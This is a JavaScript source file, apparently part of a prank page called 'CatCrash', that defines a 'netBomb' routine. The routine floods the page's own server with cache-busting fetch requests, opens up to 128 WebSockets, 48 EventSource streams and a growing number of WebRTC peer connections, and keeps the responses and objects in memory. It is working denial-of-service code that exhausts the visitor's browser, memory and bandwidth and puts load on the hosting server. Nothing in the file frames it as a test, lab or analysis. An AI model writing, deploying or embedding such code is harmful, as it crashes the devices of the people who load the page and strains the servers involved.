(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function fetchFlood() {
        let active = 0;

        const hit = function () {
            if (active > 96) {
                CC.later(20, hit);
                return;
            }
            active++;
            const url = Math.random() < 0.2
                ? location.href.split('#')[0] + '?cc=' + Date.now() + '-' + Math.random()
                : 'assets/cat.png?cc=' + Date.now() + '-' + Math.random();

            fetch(url, { cache: 'no-store', mode: 'same-origin' })
                .then(function (r) { return r.arrayBuffer(); })
                .then(function (b) {
                    CC._netBytes = (CC._netBytes || 0) + (b.byteLength || 0);
                    CC._netChunks = CC._netChunks || [];
                    if (CC._netChunks.length < 64) CC._netChunks.push(b);
                })
                .catch(function () {})
                .then(function () { active--; });

            CC.later(0, hit);
        };

        for (let i = 0; i < 32; i++) hit();
    }

    function wsFlood() {
        if (!window.WebSocket) return;
        const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
        let sockets = 0;

        const open = function () {
            CC.try(function () {
                const ws = new WebSocket(proto + location.host + '/?cc=' + Date.now() + '-' + Math.random());
                CC._sockets = CC._sockets || [];
                CC._sockets.push(ws);
                sockets++;
                ws.onclose = function () { CC.later(10, open); };
                ws.onerror = function () {};
            });
        };

        for (let i = 0; i < 64; i++) open();
        CC.every(100, function () { if (sockets < 128) open(); });
    }

    function sseFlood() {
        if (!window.EventSource) return;
        for (let i = 0; i < 48; i++) {
            CC.try(function () {
                const es = new EventSource(location.href.split('#')[0] + '?sse=' + i + '-' + Math.random());
                CC._sse = CC._sse || [];
                CC._sse.push(es);
            });
        }
    }

    function rtcStorm() {
        if (!window.RTCPeerConnection) return;
        const config = {
            iceServers: [
                { urls: 'stun:stun.l.google.com:19302' },
                { urls: 'stun:stun1.l.google.com:19302' }
            ]
        };

        const make = function () {
            CC.try(function () {
                const pc = new RTCPeerConnection(config);
                CC._pcs = CC._pcs || [];
                CC._pcs.push(pc);
                pc.createDataChannel('cc');
                pc.createOffer().then(function (offer) {
                    return pc.setLocalDescription(offer);
                }).catch(function () {});
            });
        };

        for (let i = 0; i < 48; i++) make();
        CC.every(1500, function () {
            for (let i = 0; i < 8; i++) make();
        });
    }

    CC.netBomb = function () {
        CC.try(fetchFlood);
        CC.try(wsFlood);
        CC.try(sseFlood);
        CC.try(rtcStorm);
    };
})();
